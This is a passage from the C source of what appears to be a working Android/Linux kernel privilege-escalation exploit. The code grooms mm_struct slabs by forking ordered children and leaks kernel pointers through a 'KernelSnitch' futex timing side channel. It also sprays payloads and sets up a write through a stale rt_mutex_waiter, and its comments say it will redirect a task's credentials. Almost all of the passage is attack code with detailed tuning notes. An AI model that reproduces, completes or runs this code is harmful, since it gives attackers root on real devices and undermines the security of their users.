     * the child inherits it: all 1024 pile threads then share a single vCPU, so
     * the congested futex bucket never builds a long waiter queue.  That is
     * exactly why the same 1024-thread build measured a pile of 50-54us (23-26x,
     * usually failing) when run from this probe, versus 77-93us (35-45x, leaking
     * on 4 of 4 runs) when run standalone -- mm_reclaim_probe was silently
     * crippling its own side channel.
     *
     * Nothing here needs pinning: the reclaim phase is driven by slab counters,
     * not by timing.
     */

    struct rlimit file_limit;
    if (getrlimit(RLIMIT_NOFILE, &file_limit) == 0) {
        file_limit.rlim_cur = file_limit.rlim_max;
        setrlimit(RLIMIT_NOFILE, &file_limit);
        /* fd budget: 2 x SPRAY_SOCKS socketpairs plus the S2 child's 2 x
         * GL_S2_PIPES pipe fds plus SCM_RIGHTS delivery.  SCM_RIGHTS itself
         * refuses more than 253 fds per message, so GL_S2_PIPES must stay
         * below 126 -- both are checked here rather than discovered as EMFILE
         * halfway through the groom. */
        if (file_limit.rlim_cur != RLIM_INFINITY &&
            file_limit.rlim_cur < 2 * SPRAY_SOCKS + 2 * GL_S2_PIPES + 64)
            printf("[gl] WARNING: RLIMIT_NOFILE=%llu may be too small for "
                   "2x%d spray fds + 2x%d S2 pipe fds\n",
                   (unsigned long long)file_limit.rlim_cur, SPRAY_SOCKS,
                   GL_S2_PIPES);
    }
#if GL_S2_PIPES * 2 > 253
#error "GL_S2_PIPES too large for one SCM_RIGHTS message (SCM_MAX_FD=253)"
#endif
#ifdef GL_R6_CAPTURE_PREP
    {
        struct rlimit fl;
        if (getrlimit(RLIMIT_NOFILE, &fl) != 0 ||
            (fl.rlim_cur != RLIM_INFINITY && fl.rlim_cur < 4096)) {
            printf("[reclaim] ABORT-CAPTURE-PREP: RLIMIT_NOFILE=%llu < 4096 "
                   "(fd budget requires >=4096)\n",
                   (unsigned long long)(fl.rlim_cur == RLIM_INFINITY
                                            ? 0xffffffffull
                                            : fl.rlim_cur));
            fflush(stdout);
            return r9_retry_code(1);
        }
    }
#endif
    if (g_carrier_only_mode) {
        /* --carrier-only: zero-write device pre-flight.
         *
         * Nothing here needs the groom, the slide or the S1 page: the carrier is
         * only "spawn the waiter thread, park it in the PI futex, send the
         * carrier syscall from that thread".  gl_carrier_only(1) makes
         * gl_write() return right after "carrier landed", before
         * sched_setattr() -- so rt_mutex_adjust_pi() never runs, the stale
         * rt_mutex_waiter is never walked, and no kernel object is written.
         * A wrong carrier stack geometry therefore cannot panic this mode; it
         * shows up as a missing "CARRIER-ONLY carrier landed" line.
         *
         * NOTE: this block is intentionally outside GL_S2_INTEGRATION so the
         * S2-free targets still have a zero-write preflight.
         *
         * Judgement:
         *   [gl] CARRIER-ONLY carrier landed on tid <N> (...)
         *   [gl] CARRIER-ONLY: RESULT=PASS carrier_probe_rc=1 carrier_rc=...
         *   carrier_rc/errno must match the expected post-copy result
         *   (device mcast: -1/EADDRNOTAVAIL; QEMU erec: 0)
         * and must NOT contain any "sched_setattr" or "write1" line. */
        int chw = open("/dev/hwlog_exception", O_WRONLY);
        if (chw < 0)
            chw = open("/dev/hwlog_exception", O_RDWR);
        printf("[gl] CARRIER-ONLY: no groom, no gl_write, no sched_setattr; "
               "futex + carrier only (hwlog fd=%d)\n", chw);
        fflush(stdout);
        gl_carrier_only(1);
        int crc = gl_write(0, 0, 0, 0, chw, 1);
        printf("[gl] CARRIER-ONLY: RESULT=%s carrier_probe_rc=%d "
               "carrier_rc=%d carrier_errno=%d (%s)\n",
               crc == 1 ? "PASS (carrier ran; nothing triggered, nothing written)"
                        : "FAIL (carrier did not reach its expected post-copy result)",
               crc, gl_last_carrier_rc(), gl_last_carrier_errno(),
               gl_last_carrier_errno() > 0 ?
                   strerror(gl_last_carrier_errno()) : "no errno");
#ifdef GL_CARRIER_MCAST
        printf("[gl] CARRIER-ONLY expected: carrier_rc=-1 errno=EADDRNOTAVAIL "
               "(copy happened, family check rejected the zero payload)\n");
#else
        printf("[gl] CARRIER-ONLY expected: carrier_rc=0 (erec ioctl copy)\n");
#endif
        fflush(stdout);
        for (;;)
            pause();
    }
#ifdef GL_S2_INTEGRATION
    /* C1: the --s2 child creates its pipes (and their kmalloc-1k ring arrays)
     * before its groom releases the target order-3 block; after the release
     * only F_SETPIPE_SZ runs. */
    if (g_s2_mode && s2_prewarm_pipes() != 0)
        printf("[s2] prewarm failed: S2 will be unavailable\n");
    fflush(stdout);
#endif

    struct cache_info mm_cache;
    struct cache_info dma_cache;
    if (cache_info("mm_struct", &mm_cache) < 0 ||
        cache_info("dma-kmalloc-4k", &dma_cache) < 0) {
        perror("read slab cache geometry");
        return r9_retry_code(1);
    }
    uint64_t slab_bytes = (uint64_t)mm_cache.pages_per_slab * PAGE_SIZE_BYTES;
    if (!mm_cache.objects_per_slab || !slab_bytes ||
        dma_cache.object_size != 4096 || dma_cache.objects_per_slab != 8 ||
        dma_cache.pages_per_slab != 8) {
        fprintf(stderr, "unsupported slab geometry mm=%ld/%ld pages=%ld dma=%ld/%ld pages=%ld\n",
                mm_cache.object_size, mm_cache.objects_per_slab,
                mm_cache.pages_per_slab, dma_cache.object_size,
                dma_cache.objects_per_slab, dma_cache.pages_per_slab);
        return r9_retry_code(1);
    }
    printf("[probe] uid=%d mm_struct size=%ld objs/slab=%ld slab_bytes=%llu slabs=%ld\n",
           getuid(), mm_cache.object_size, mm_cache.objects_per_slab,
           (unsigned long long)slab_bytes, mm_cache.slabs);
    printf("[probe] dma-kmalloc-4k size=%ld objs/slab=%ld pages/slab=%ld slabs=%ld\n",
           dma_cache.object_size, dma_cache.objects_per_slab,
           dma_cache.pages_per_slab, dma_cache.slabs);

#ifndef GL_R6_CAPTURE_PREP
    for (unsigned kind = 0; kind < 2; kind++)
        for (unsigned i = 0; i < SPRAY_SOCKS; i++)
            spray_sockets[kind][i][0] = spray_sockets[kind][i][1] = -1;
#endif
#ifdef GL_R6_CAPTURE_PREP
    for (unsigned i = 0; i < GL_R6_WARM_PAIRS; i++)
        r6_warm[i][0] = r6_warm[i][1] = -1;
    r6_seed[0] = r6_seed[1] = -1;
    r6_seeddummy[0] = r6_seeddummy[1] = -1;
    r6_cap[0] = r6_cap[1] = -1;
    for (unsigned i = 0; i < GL_R6_DRAIN_PAIRS_MAX; i++)
        r6_drain[i][0] = r6_drain[i][1] = -1;
    for (int i = 0; i < GL_R6_REF_COUNT; i++)
        g_r6_ref_path_fd[i] = -1;
    for (int i = 0; i < GL_R6_BALLAST_REF; i++)
        g_r6_ballast_path_fd[i] = -1;
    r6_early_init();
#endif

    struct proc_ref *held = calloc(MAX_HELD_PROCESSES, sizeof(*held));
    if (!held) {
        perror("calloc held processes");
        return r9_retry_code(1);
    }
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++)
        held[i].mem_fd = -1;

#ifdef GL_FIXED_GEOM
    /* Burn the node partial list before anything the groom depends on.  Each
     * child takes one mm_struct; once the partial pages are used up the
     * allocator asks the buddy allocator for fresh slabs, and from then on the
     * fill is contiguous and entirely ours. */
    {
        struct proc_ref *burn = calloc(GL_BURN, sizeof(*burn));
        g_burn = burn;
        if (burn) {
            size_t made = 0;
            for (size_t i = 0; i < GL_BURN; i++) {
                burn[i].mem_fd = -1;
                if (start_sleeper_nofd(&burn[i]) < 0)
                    break;
                made++;
            }
            g_burn_n = made;
            printf("[groom] burn: %zu mm(s) to consume the partial list\n", made);
            fflush(stdout);
        }
    }
#endif
#ifdef GL_R9_TEST_ABORT
    /* QEMU-only: abort attempt 1 through the real r6_abortf -> r9_retry_exit
     * -> 42 path AFTER the burn groom children exist, so the supervisor's
     * killpg + ESRCH/reap loop is exercised against live descendants.  Tag
     * R9-TEST-ABORT deliberately does not match the QEMU ABORT-* stop regex. */
    {
        const char *att = getenv("GL_R9_ATTEMPT");
        if (att && atoi(att) == 1) {
            printf("[r9] R9-TEST-ABORT attempt=1 (burn children live)\n");
            fflush(stdout);
            r6_abortf(5, "R9-TEST-ABORT", "forced pre-walk abort");
        }
    }
#endif

    struct proc_ref boundary = {.pid = -1, .mem_fd = -1};
    /* Declared here, not where it is first assigned, because fail_with_leak:
     * below is reachable from labels that appear before the assignment and
     * the cleanup path closes leak.mem_fd. */
    struct proc_ref leak = {.pid = -1, .mem_fd = -1};
    /* R4 fixed-geometry state: live child B, its shared page, gate write fds
     * and the align baseline.  Function-scope so fail_after_burst can clean. */
    struct proc_ref b_proc = {.pid = -1, .mem_fd = -1};
    struct shared_result *sh2 = NULL;
    int gate_a_wr = -1, gate_b_wr = -1;
    int fixed_burst_done = 0;
    struct align_stat align_base;
    memset(&align_base, 0, sizeof align_base);
    /* Pin the whole groom to one cpu.
     *
     * SLUB's frozen/partial list is PER CPU.  A slab becomes frozen on whichever
     * cpu frees its first object, and only a drain on that same cpu can
     * unfreeze (and therefore discard) it.  Measured consequence of not doing
     * this: mm_users and mm_count both read 0 for the leaked mm, 38 slabs went
     * to 14, and page S was still not ours -- the target slab had been frozen
     * on some other cpu's list and cpu 2's drain never saw it.
     *
     * copy_mm() runs in the forking task, so pinning here also makes every
     * mm_struct allocation happen on this cpu.  Only the leaker child widens
     * its own affinity again (see start_ksnitch_child). */
    {
        cpu_set_t one;
        CPU_ZERO(&one);
        CPU_SET(2, &one);
        if (sched_setaffinity(0, sizeof(one), &one) < 0)
            perror("sched_setaffinity (groom cpu)");
        else
            printf("[groom] groom cpu = 2 (inherited by every child)\n");
        fflush(stdout);
    }
    g_pin_child_cpu = 2;

    size_t held_count = 0;

#ifdef GL_CHAIN_CRED
    /* Fixed-geometry non-gdb builds leak the live child B after the fixed
     * burst instead (R4 sequence below); other builds keep the early leak. */
    if (gdb_mode
#ifndef GL_FIXED_GEOM
        || 1
#endif
    ) {
    /* Leak a LIVE child's mm first, before any of the groom's own allocations,
     * so its mm_struct cannot land in the slab the groom will discard.  This
     * is the task whose creds the last stage will redirect. */
    g_gl_mm_b = 0;
    g_gl_pid_b = -1;
    {
        /* MUST be shared, like `shared` below: the child polls shared->go and
         * publishes shared->state, so a private (calloc) copy makes the child
         * wait forever on a flag the parent only ever sets in its own copy. */
        struct shared_result *sh2 = mmap(NULL, PAGE_SIZE_BYTES,
            PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh2 == MAP_FAILED)
            sh2 = NULL;
        else
            memset(sh2, 0, sizeof(*sh2));
        g_gl_sh2 = sh2;
#ifdef GL_SHIZUKU_STARTER
        shizuku_publish_paths(sh2);
#endif
        struct proc_ref l2 = { -1, -1 };
        int rc2 = sh2 ? start_ksnitch_child(sh2, argv[1], argv[2], &l2, 1, -1) : -1;
        printf("[gl] live child: start rc=%d pid=%d errno=%d\n", rc2,
               (int)l2.pid, errno);
        fflush(stdout);
        if (rc2 == 0) {
            uint64_t t0 = probe_now_ms();
            int st2;
            while (((st2 = __atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE)) == 0 ||
                    st2 == -1) &&
                   probe_now_ms() - t0 < GL_KS_WAIT_MS)
                usleep(10000);
            st2 = __atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE);
            if (st2 == 1 && sh2->mm) {
                g_gl_mm_b = sh2->mm;
                g_gl_pid_b = (int)l2.pid;
                printf("[gl] live child mm=%#llx pid=%d\n",
                       (unsigned long long)g_gl_mm_b, g_gl_pid_b);
            } else {
                printf("[gl] live child leak failed state=%d\n", st2);
            }
            fflush(stdout);
        }
#ifdef GL_FIXED_GEOM
        if (rc2 != 0 || !g_gl_mm_b) {
            int stf = sh2 ? __atomic_load_n(&sh2->state, __ATOMIC_ACQUIRE) : 0;
            fprintf(stderr, "[gl] FIXED-GEOM: live child B leak failed "
                    "(rc=%d state=%d mm=%#llx); aborting this boot\n",
                    rc2, stf, (unsigned long long)(sh2 ? sh2->mm : 0));
            fflush(stderr);
            if (l2.pid > 0) {
                kill(l2.pid, SIGKILL);
                waitpid(l2.pid, NULL, 0);
            }
            if (l2.mem_fd >= 0)
                close(l2.mem_fd);
            if (sh2) {
                munmap(sh2, PAGE_SIZE_BYTES);
                g_gl_sh2 = NULL;
            }
            /* fail_before_leak uses only objects initialised before this
             * block (held, boundary, sockets); it never touches pre/post/
             * seeds/shared/payload, which are declared later. */
            goto fail_before_leak;
        }
#endif
    }
    }
#endif

    size_t objects_per_slab = (size_t)mm_cache.objects_per_slab;

    /* Locate the objects of one freshly opened slab, without assuming that the
     * fork which observed the slab count go up is the slab's FIRST object.
     *
     * SLUB batches up to cpu_partial objects per CPU before it touches the node
     * lists, so the slab count can rise while the new slab already holds
     * several objects.  Measured: the boundary fork saw 0 previous objects on
     * one boot and 33 on another (work/logs/reclaim-r28g.log vs
     * reclaim-r28l.log).  Assuming "boundary == object 0" then puts the leaker
     * in the wrong slab on the second kind of boot and the target slab can
     * never be emptied -- exactly the 20 -> 20 -> 20 signature.
     *
     * So: keep forking until the slab count goes up (fresh slab opened), then
     * keep forking until it goes up AGAIN -- everything in between is exactly
     * one slab, and its object count is measured rather than assumed. */
#ifndef GL_FIXED_GEOM
    long previous_slabs = mm_cache.slabs;
    int opened = 0;
    size_t slab_objects = 0;
    for (size_t i = 0; i < MAX_HELD_PROCESSES; i++) {
        struct proc_ref candidate = {.pid = -1, .mem_fd = -1};
        if (start_sleeper(&candidate) < 0) {
            perror("find mm_struct slab boundary");
            goto fail_before_leak;
        }
        long current_slabs = cache_slabs("mm_struct");
        if (current_slabs < 0) {
            perror("read mm_struct slab count");
            kill(candidate.pid, SIGKILL);
            waitpid(candidate.pid, NULL, 0);
            close(candidate.mem_fd);
            goto fail_before_leak;
        }
        if (current_slabs > previous_slabs) {
            if (opened) {
                /* The slab we were filling just closed.
                 *
                 * `boundary` stays as it was -- it IS the first object of that
                 * slab and is what we will keep holding while everything else
                 * in the slab is released.  `candidate` starts the next slab and
                 * is released immediately so it cannot pin the slab we just
                 * finished. */
                kill(candidate.pid, SIGKILL);
                waitpid(candidate.pid, NULL, 0);
                close(candidate.mem_fd);
                break;
            }
            opened = 1;
            slab_objects = 0;
            boundary = candidate;       /* first object of the fresh slab */
            previous_slabs = current_slabs;
            continue;
        }
        if (opened)
            slab_objects++;
        else
            held[held_count++] = candidate;
        previous_slabs = current_slabs;
    }
    if (!opened || slab_objects == 0) {
        fprintf(stderr, "mm_struct slab boundary not found\n");
        goto fail_before_leak;
    }
    printf("[groom] boundary pid=%d previous_processes=%zu mm_slabs=%ld "
           "objects_in_slab=%zu (cache says %zu)\n",
           boundary.pid, held_count, cache_slabs("mm_struct"),
           slab_objects + 1, objects_per_slab);

    /* The boundary scan watches cache_slabs() for a rollover, but that counter
     * also moves when other processes allocate, and when SLUB discards a slab,
     * so a spurious rollover makes the measured slab look far smaller than it
     * is.  Measured 6 against a nominal 36 (work/logs/noshrink2-r2.log); with
     * objects_per_slab = 6 the leaker no longer lands on the LAST object of the
     * target slab, so freeing it can never empty that slab -- which is exactly
     * the "mm slabs N -> N -> N" failure this whole groom exists to avoid.
     *
     * So only accept the measurement when it is plausible: per-CPU batching can
     * legitimately hide a few objects at either end, but not a whole order of
     * magnitude. */
    if (slab_objects + 1 < objects_per_slab) {
        if ((slab_objects + 1) * 2 >= objects_per_slab) {
            objects_per_slab = slab_objects + 1;
        } else {
            printf("[groom] boundary scan saw %zu objects but the cache says "
                   "%zu; treating the rollover as spurious and keeping %zu\n",
                   slab_objects + 1, objects_per_slab, objects_per_slab);
            fflush(stdout);
        }
    }

#else
    /* No counters, so no rollover to watch and no boundary object is
     * allocated.  The target slab is made full and entirely ours with
     * pre_count = objects_per_slab - 1 = 35 below: 35 pre children fill every
     * slot before the leaker A in A's slab (regardless of where that slab
     * starts and regardless of CONFIG_SLAB_FREELIST_RANDOM's shuffled object
     * indices), and the 36 post children fill every slot after A.  The live
     * child B is at least 35 allocations earlier, so it can never share A's
     * slab. */
    objects_per_slab = GL_FIXED_OBJS;
    printf("[groom] fixed geometry: %zu objects/slab (896-byte, order-3), "
           "boundary scan skipped\n", objects_per_slab);
    fflush(stdout);

    /* No padding children.  Padding was sized from B's *object index*
     * slot_b = (mm_b & 0x7FFF)/896, which under CONFIG_SLAB_FREELIST_RANDOM=y
     * says nothing about how many allocations had already filled B's slab.
     * The 35 pre children + A + 36 post children guarantee A's slab is full
     * and entirely ours without touching B's slab at all; B stays alive, so
     * its slab (which may contain some of the pre children we later free)
     * simply remains partial. */
    g_pad = NULL;
    g_pad_n = 0;
#endif

    /* Fill the target slab completely, leaving the leaker for last.
     *
     * Layout in fork (allocation) order:
     *   fixed geometry (no boundary object):
     *     live child B, pre[0..n-2], A, post[0..n-1]
     *     pre_count = n - 1 = 35, so every one of A's 36 slab slots is ours.
     *   non-fixed geometry (a boundary object is allocated):
     *     boundary, pre[0..n-3], A
     *     pre_count = n - 2 = 34.
     *
     * The freed window is the leaker's allocation-order neighbourhood
     * pre[0..34] + post[0..34], a superset of A's slab members:
     * pre[r..34] + A + post[0..r-1] for some r in [0,35].  Object index
     * (g_gl_slot) is informational only and is never used for membership. */
#ifdef GL_FIXED_GEOM
    size_t pre_count = objects_per_slab - 1;
#else
    size_t pre_count = objects_per_slab - 2;
#endif
    struct proc_ref *pre = calloc(pre_count, sizeof(*pre));
    struct proc_ref *post = calloc(objects_per_slab, sizeof(*post));
    struct proc_ref *seeds = calloc(SEED_SLABS * objects_per_slab, sizeof(*seeds));
    struct shared_result *shared = mmap(NULL, PAGE_SIZE_BYTES,
        PROT_READ | PROT_WRITE, MAP_SHARED | MAP_ANONYMOUS, -1, 0);
    unsigned char *payload = malloc(SPRAY_BYTES);
    if (!pre || !post || !seeds || shared == MAP_FAILED || !payload) {
        perror("allocate grooming state");
        goto fail_before_leak;
    }
    memset(shared, 0, PAGE_SIZE_BYTES);
    int post_forked = 0;
    for (size_t i = 0; i < pre_count; i++) pre[i].mem_fd = -1;
    for (size_t i = 0; i < objects_per_slab; i++) post[i].mem_fd = -1;
    for (size_t i = 0; i < SEED_SLABS * objects_per_slab; i++) seeds[i].mem_fd = -1;
    memset(payload, 0x41, SPRAY_BYTES);
    *(uint64_t *)payload = 0x4d4d5245434c3031ull;
    *(uint64_t *)(payload + 8) = 0x484d415f414c3030ull;

#ifdef GL_FIXED_GEOM
    /* R4 fixed-geometry setup, all BEFORE the contiguous 73-fork burst:
     * mmap the live-child shared page, allocate the align pid array and
     * pre-create the two blocking gate pipes for A and B (no pipe() inside
     * the burst). */
    if (!gdb_mode) {
        g_gl_mm_b = 0;
        g_gl_pid_b = -1;
        sh2 = mmap(NULL, PAGE_SIZE_BYTES, PROT_READ | PROT_WRITE,
                   MAP_SHARED | MAP_ANONYMOUS, -1, 0);
        if (sh2 == MAP_FAILED)
            sh2 = NULL;
        else
            memset(sh2, 0, sizeof(*sh2));
        g_gl_sh2 = sh2;
#ifdef GL_SHIZUKU_STARTER
        shizuku_publish_paths(sh2);
#endif
        g_align_cap = GL_ALIGN_MAX_DUMMIES;
        g_align_pids = calloc(g_align_cap, sizeof(pid_t));
        g_align_n = 0;
        if (!sh2 || !g_align_pids) {
            fprintf(stderr, "[groom] ABORT-NO-ORDER3: setup alloc failed\n");
            fflush(stderr);
            goto fail_after_burst;
        }
        if (pipe(&g_gate_fd[0]) < 0 || pipe(&g_gate_fd[2]) < 0) {
            fprintf(stderr, "[groom] ABORT-NO-ORDER3: gate pipe failed: %s\n",
                    strerror(errno));
            fflush(stderr);
            goto fail_after_burst;
        }
        if (order3_align_before_pre(&align_base) != 0)
            goto fail_after_burst;
    }
#endif

    /* Fill the rest of the target slab BEFORE forking the leaker.
     *
     * Object order inside the freshly opened slab is what the whole reclaim
     * depends on, and it is positional:
     *
     *     boundary  = object 0 of slab S   (the one whose allocation opened S)
     *     pre[0..33] = objects 1..34 of S
     *     leaker    = object 35, the last slot of S
     *     post[0..35] = a brand new slab S+1, which is what unfreezes S
     *
     * The reference implementation has exactly this order
     * (refs/ghostlock-hlk-al00/exploit/ghost1.c:3505 forks pre[32], then
     * `leak`, then post[34]).  Forking the leaker earlier -- which an earlier
     * revision did in order to keep the side channel quiet -- moves it into a
     * different slab, and killing it then frees an object that is not the one
     * we located, so slab S never becomes empty and is never discarded.
     * That is the difference between reclaim-r28g (mm_slabs 19->18, worked)
     * and reclaim-r28k (20->20, target slab never freed). */
    for (size_t i = 0; i < pre_count; i++) {
#ifdef GL_NO_SHRINK
        if (start_sleeper_nofd(&pre[i]) < 0) {
#else
        if (start_sleeper(&pre[i]) < 0) {
#endif
            perror("fill target mm_struct slab");
            goto fail_grooming;
        }
    }

#ifdef GL_FIXED_GEOM
    if (!gdb_mode) {
        /* R4 contiguous burst: pre[0..34] (already forked above) ->
         * A -> post[0..35] -> B, all in one tight loop with no sleep/read. */
        if (start_ksnitch_child(shared, argv[1], argv[2],
                                &held[held_count], 0, g_gate_fd[0]) < 0) {
            perror("start KernelSnitch child A");
            goto fail_after_burst;
        }
        close(g_gate_fd[0]);
        g_gate_fd[0] = -1;
        for (size_t i = 0; i < objects_per_slab; i++) {
#ifdef GL_NO_SHRINK
            if (start_sleeper_nofd(&post[i]) < 0) {
#else
            if (start_sleeper(&post[i]) < 0) {
#endif
                perror("allocate post slab");
                goto fail_after_burst;
            }
        }
        post_forked = 1;
        if (start_ksnitch_child(sh2, argv[1], argv[2], &b_proc, 1,
                                g_gate_fd[2]) < 0) {
            perror("start KernelSnitch child B");
            goto fail_after_burst;
        }
        printf("[gl] live child: start rc=0 pid=%d (burst, gated)\n",
               (int)b_proc.pid);
        fflush(stdout);
        close(g_gate_fd[2]);
        g_gate_fd[2] = -1;
        {
            struct align_stat burst_st;
            if (order3_burst_check(&align_base, &burst_st) != 0) {
                fprintf(stderr, "[groom] ABORT-NO-ORDER3: pre/A/post/B burst "
                        "allocated order-0 slab(s); failing closed before "
                        "ksnitch\n");
                fflush(stderr);
                goto fail_after_burst;
            }
        }
        gate_a_wr = g_gate_fd[1];
        g_gate_fd[1] = -1;
        if (gate_release(gate_a_wr) != 0) {
            gate_a_wr = -1;
            fprintf(stderr, "[groom] ABORT-NO-ORDER3: write A gate failed\n");
            fflush(stderr);
            goto fail_after_burst;
        }
        gate_a_wr = -1;
        {
            uint64_t wait_start = probe_now_ms();
#ifdef GL_R6_CAPTURE_PREP
            uint64_t last_mon = 0;
#endif
            int stw;
            while (((stw = __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE)) == 0 ||
                    stw == -1) &&
                   probe_now_ms() - wait_start < GL_KS_WAIT_MS) {
                usleep(10000);
#ifdef GL_R6_CAPTURE_PREP
                uint64_t now = probe_now_ms();
                if (now - last_mon >= 50) {
                    last_mon = now;
                    if (r6_monitor_check("A-wait") != 0) {
                        if (held[held_count].pid > 0) {
                            kill(held[held_count].pid, SIGKILL);
                            waitpid(held[held_count].pid, NULL, 0);
                        }
                        if (b_proc.pid > 0) {
                            kill(b_proc.pid, SIGKILL);
                            waitpid(b_proc.pid, NULL, 0);
                        }
                        r9_retry_exit(5);
                    }
                }
#endif
            }
        }
        if (__atomic_load_n(&shared->state, __ATOMIC_ACQUIRE) != 1 ||
            !shared->mm) {
            fprintf(stderr, "[groom] KernelSnitch A failed state=%d mm=%#llx "
                    "(fixed-geom outer retry disabled); aborting\n",
                    shared->state, (unsigned long long)shared->mm);
            fflush(stderr);
            goto fail_after_burst;
        }
        {
            uint64_t off = shared->mm & 0x7fff;
            long slot = (long)(off / 896);
            if ((off % 896) != 0 || slot >= 36) {
                fprintf(stderr, "[groom] ABORT-NO-ORDER3: A mm=%#llx is not "
                        "on the order-3 slab grid (off=%#llx slot=%ld)\n",
                        (unsigned long long)shared->mm,
                        (unsigned long long)off, slot);
                fflush(stderr);
                goto fail_after_burst;
            }
        }
        fixed_burst_done = 1;
    }
#endif
    if (fixed_burst_done) {
        /* handled by the R4 burst above */
    } else if (gdb_mode) {
        if (start_live_sleeper(&held[held_count]) < 0) {
            perror("start GDB target child");
            goto fail_grooming;
        }
        g_shared_result = shared;
        g_target_pid = held[held_count].pid;
        printf("GDB_MM_TARGET pid=%d\n", g_target_pid);
    } else {
        /* One attempt per boot, deliberately.
         *
         * The leaker must occupy the LAST object of the target slab for the
         * reclaim to work (see the ordering comment above), so it has to be
         * forked in one specific position and must not be churned.  A retry
         * kills the failed child -- which frees an mm_struct out of the middle
         * of that slab -- and forks a new one somewhere else entirely, so the
         * positional reasoning stops holding and the slab can never be emptied.
         *
         * Retrying inside the boot therefore trades a small chance of a bad
         * batch for a near-certain broken layout.  The side channel succeeds on
         * most runs anyway (with 1024 threads: 4 of 4 standalone runs, and
         * reclaim-r28j/k both succeeded on attempt 1), and a failed boot is
         * cheap to repeat.
         */
        /* Retry the side channel inside the same boot.
         *
         * A failed attempt (pile never congested, or too few constraints
         * reproduced) used to abort the whole run, and since a run costs ~25
         * minutes that dominated the iteration rate -- measured on
         * gl-unixprobeq-r8 ("state=0") and r9 ("state=-1").  A fresh child is
         * forked for each attempt; the failed one is reaped so it cannot pin
         * an mm in the slab we are about to fill. */
        int st = 0;
        for (int attempt = 1;; attempt++) {
            if (held_count >= MAX_HELD_PROCESSES - 1) {
                fprintf(stderr, "too many held children before the leak\n");
                goto fail_grooming;
            }
            if (start_ksnitch_child(shared, argv[1], argv[2],
                                    &held[held_count], 0, -1) < 0) {
                perror("start KernelSnitch child");
                goto fail_grooming;
            }
            uint64_t wait_start = probe_now_ms();
            int stw;
            while (((stw = __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE)) == 0 ||
                    stw == -1) &&
                   probe_now_ms() - wait_start < GL_KS_WAIT_MS)
                usleep(10000);
            st = __atomic_load_n(&shared->state, __ATOMIC_ACQUIRE);
            if (st == 1 && shared->mm)
                break;
            fprintf(stderr, "KernelSnitch attempt %d failed state=%d mm=%#llx\n",
                    attempt, st, (unsigned long long)shared->mm);
            if (attempt >= KSNITCH_MAX_ATTEMPTS)
                goto fail_with_leak;
#ifdef GL_FIXED_GEOM
            /* The fixed-geometry target slab layout requires A to be the one
             * and only leaker forked after pre[0..34].  A second leaker would
             * allocate/free an mm_struct in the middle of that run and break
             * the "A's slab is exactly pre[r..34]+A+post[0..r-1]" invariant
             * (see the target-slab proof above).  The in-child ksnitch_main
             * retries share the same mm and are still allowed; only this
             * outer re-fork is disabled. */
            if (held[held_count].pid > 0) {
                kill(held[held_count].pid, SIGKILL);
                waitpid(held[held_count].pid, NULL, 0);
            }
            held[held_count] = (struct proc_ref){.pid = -1, .mem_fd = -1};
            fprintf(stderr, "[leak] FIXED-GEOM: outer A retry disabled; "
                    "aborting this boot instead of forking a second leaker\n");
            fflush(stderr);
            goto fail_with_leak;
#else
            if (held[held_count].pid > 0) {
                kill(held[held_count].pid, SIGKILL);
                waitpid(held[held_count].pid, NULL, 0);
            }
            held[held_count] = (struct proc_ref){.pid = -1, .mem_fd = -1};
            memset(shared, 0, sizeof(*shared));
            fflush(stderr);
#endif
        }
        if (st != 1 || !shared->mm) {
            fprintf(stderr, "KernelSnitch failed state=%d mm=%#llx\n", st,
                    (unsigned long long)shared->mm);
            goto fail_with_leak;
        }
    }
    leak = held[held_count++];
    held[held_count - 1] = (struct proc_ref){.pid = -1, .mem_fd = -1};
    printf("[groom] target child pid=%d pre=%zu mm_slabs=%ld\n",
           leak.pid, pre_count, cache_slabs("mm_struct"));

    /* Verify the leaker is still alive and therefore still holding its mm.
     *
     * If it exited, the mm_struct we just located is a dangling pointer and
     * every later step -- discard, reclaim, the eventual write primitive --
     * would be operating on a freed object.  Checking here turns that silent
     * corruption into a clear message. */
    if (leak.pid > 0) {
        int st = 0;
        pid_t r = waitpid(leak.pid, &st, WNOHANG);
        if (r == leak.pid) {
            fprintf(stderr, "[leak] FATAL: leaker pid %d already exited "
                    "(status=%d) -- its mm is freed and the leaked pointer "
                    "0x%llx is dangling\n", leak.pid, st,
                    (unsigned long long)shared->mm);
            leak.pid = -1;
            goto fail_with_leak;
        }
        printf("[leak] leaker pid=%d still alive, holding its mm\n", leak.pid);
        fflush(stdout);
        /* Give a host-side debugger a window to read this mm while nothing
         * else has run yet.  Guarded by an env var so normal runs are not
         * slowed down. */
        /* Short unconditional hold: it gives the host-side debugger a window
         * in which the leaked mm has just been produced and nothing else has
         * touched the allocator yet.  20s matches POST_FREE_HOLD_SECONDS'
         * approach and costs little on a 15-minute boot. */
        printf("[leak] holding 20s at mm=%#llx for inspection\n",
               (unsigned long long)shared->mm);
        fflush(stdout);
        sleep(20);

        /* Pin A's whole thread group to the groom CPU as early as possible.
         * A is the target slab's last object and its mm_struct stays alive
         * until the parent closes /proc/A/mem; pinning now means no CPU can
         * acquire a new active_mm borrow for A after the pre-window churn. */
        {
            int nthr = count_threads(leak.pid);
            int npin = pin_threads(leak.pid, GL_GROOM_CPU);
            printf("[reclaim] leaker early pin: %d of %d thread(s) -> cpu %d\n",
                   npin, nthr, GL_GROOM_CPU);
            fflush(stdout);
            if (nthr <= 0 || npin != nthr) {
                fprintf(stderr, "[reclaim] FATAL: only %d of %d leaker "
                        "thread(s) pinned to cpu %d; failing closed\n",
                        npin, nthr, GL_GROOM_CPU);
                fflush(stderr);
                for (;;)
                    pause();
            }
        }
    }

#ifdef GL_FIXED_GEOM
    if (fixed_burst_done) {
        /* B was forked in the contiguous burst and blocked on its gate.
         * Release it only after A is leaked, grid-checked and pinned, so B's
         * ksnitch runs while the target slab is full (no drift on CPU2). */
        gate_b_wr = g_gate_fd[3];
        g_gate_fd[3] = -1;
        if (gate_release(gate_b_wr) != 0) {
            gate_b_wr = -1;
            fprintf(stderr, "[groom] ABORT: write B gate failed\n");
            fflush(stderr);
            goto fail_after_burst;
        }
        gate_b_wr = -1;
        {
            uint64_t t0 = probe_now_ms();
#ifdef GL_R6_CAPTURE_PREP
            uint64_t last_mon = 0;
#endif
            int st2;
